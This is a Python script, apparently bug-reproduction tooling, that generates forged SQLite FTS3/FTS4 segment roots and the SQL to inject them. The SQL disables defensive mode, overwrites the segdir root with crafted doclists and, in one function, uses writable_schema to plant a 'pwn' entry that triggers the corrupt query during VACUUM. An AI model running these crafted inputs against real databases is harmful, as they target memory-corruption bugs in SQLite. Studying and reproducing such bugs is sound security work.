#!/usr/bin/env python3
"""genroot.py - generateur de racines forgees FTS3/FTS4 pour le bug 49.

Famille de base (test amont fts3corrupt5 2.2) : deux termes "aa"/"bb", chacun avec
un doclist = [varint docid][poslist ... 0x00]. La racine est :
    varint(0) + varint(2) + "aa" + varint(len(d1)) + d1
  + varint(0) + varint(2) + "bb" + varint(len(d2)) + d2

API Python :
  fts3varint(v) -> bytes
  build_root(d1: bytes, d2: bytes) -> bytes
  sql_mem(root, fts="fts4") -> SQL (base memoire, .dbconfig defensive off)
  sql_vacuum(root) -> SQL (base "VACUUM smuggled", comme bug49-273)
"""
import sys


def fts3varint(v):
    """Varint FTS3 (7 bits, poids faible d'abord, 0x80 = continuation)."""
    out = bytearray()
    while True:
        c = v & 0x7F
        v >>= 7
        if v:
            out.append(c | 0x80)
        else:
            out.append(c)
            break
    return bytes(out)


def build_root(d1, d2, t1=b"aa", t2=b"bb"):
    return (
        fts3varint(0) + fts3varint(len(t1)) + t1 + fts3varint(len(d1)) + d1
        + fts3varint(0) + fts3varint(len(t2)) + t2 + fts3varint(len(d2)) + d2
    )


def sql_mem(root, fts="fts4", rowid=1, text="aa bb"):
    return (
        ".dbconfig defensive off\n"
        "CREATE VIRTUAL TABLE t2 USING %s(a);\n"
        "INSERT INTO t2(rowid, a) VALUES(%d, '%s');\n"
        "UPDATE t2_segdir SET root = x'%s';\n"
        "SELECT rowid FROM t2 WHERE t2 MATCH 'aa* NEAR bb*';\n"
    ) % (fts, rowid, text, root.hex())


def sql_vacuum(root):
    return (
        ".dbconfig defensive off\n"
        "CREATE VIRTUAL TABLE t2 USING fts4(a);\n"
        "INSERT INTO t2(rowid, a) VALUES(1, 'aa bb');\n"
        "UPDATE t2_segdir SET root = x'%s';\n"
        "CREATE VIEW pwn AS SELECT 1;\n"
        "PRAGMA writable_schema=ON;\n"
        "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) SELECT 'table','pwn',tbl_name,rootpage,"
        "'CREATE TABLE IF NOT EXISTS pwn AS SELECT rowid FROM t2 WHERE t2 MATCH ''aa* NEAR bb*''' "
        "FROM sqlite_schema WHERE name='t2_content';\n"
        "PRAGMA writable_schema=RESET;\n"
    ) % root.hex()


# --- test amont 2.2 (701 o) tel que reconstruit par bug49-273
D1_HEAD = bytes.fromhex(
    "019401070707f8ffffffffffffffff010506070808080408070507030605050703070608070605080703"
)
D2_HEAD = bytes.fromhex(
    "015505050807060708060506040707080603040807080708060407060803070507070803080806030305060606"
)


def stock_doclists(n=300, fill=b"\x07"):
    d1 = D1_HEAD + fill * n + b"\x00"
    d2 = D2_HEAD + fill * n + b"\x00"
    return d1, d2


if __name__ == "__main__":
    out = sys.argv[1] if len(sys.argv) > 1 else "stock.sql"
    d1, d2 = stock_doclists()
    root = build_root(d1, d2)
    open(out, "w").write(sql_mem(root))
    print("wrote", out, "root", len(root), "d1", len(d1), "d2", len(d2))
